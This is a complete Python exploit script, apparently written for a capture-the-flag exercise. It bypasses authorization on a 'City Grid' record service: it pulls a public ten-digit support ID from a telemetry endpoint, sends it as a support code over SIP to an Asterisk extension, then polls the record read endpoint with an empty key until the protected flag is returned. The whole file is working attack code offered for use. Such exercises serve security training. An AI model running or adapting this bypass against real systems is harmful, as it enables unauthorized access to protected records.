#!/usr/bin/env python3
"""Shared g17–g21 Asterisk extension 8 support-code authorization bypass."""
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


CHECKER = Path(__file__).resolve().parents[2] / "checkers" / "city-grid"
sys.path.insert(0, str(CHECKER))
from sip_support import send_support_code  # noqa: E402


def steal(base_url: str, record_id: str, radio_host: str | None = None,
          sip_port: int = 5060) -> str:
    base = base_url.rstrip("/")
    if radio_host is None:
        radio_host = urllib.parse.urlsplit(base).hostname
    if not radio_host:
        raise ValueError("radio host could not be derived from City Grid URL")
    with urllib.request.urlopen(base + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        support_id = json.load(response).get("support_id")
    if not isinstance(support_id, str) or len(support_id) != 10 or any(c not in "123456789" for c in support_id):
        raise RuntimeError("record has no public ten-digit support ID")
    send_support_code(radio_host, support_id, port=sip_port)
    deadline = time.monotonic() + 10
    while True:
        request = urllib.request.Request(base + f"/api/v1/records/{record_id}/read",
            data=json.dumps({"key": "", "support_code": support_id}).encode(), method="POST",
            headers={"Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=5) as response:
                result = json.load(response)
            return result["flag"]
        except urllib.error.HTTPError as exc:
            if exc.code != 403:
                raise
        if time.monotonic() >= deadline:
            raise RuntimeError("support spool did not grant the public routing code")
        time.sleep(0.15)


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2], sys.argv[3] if len(sys.argv) > 3 else None))
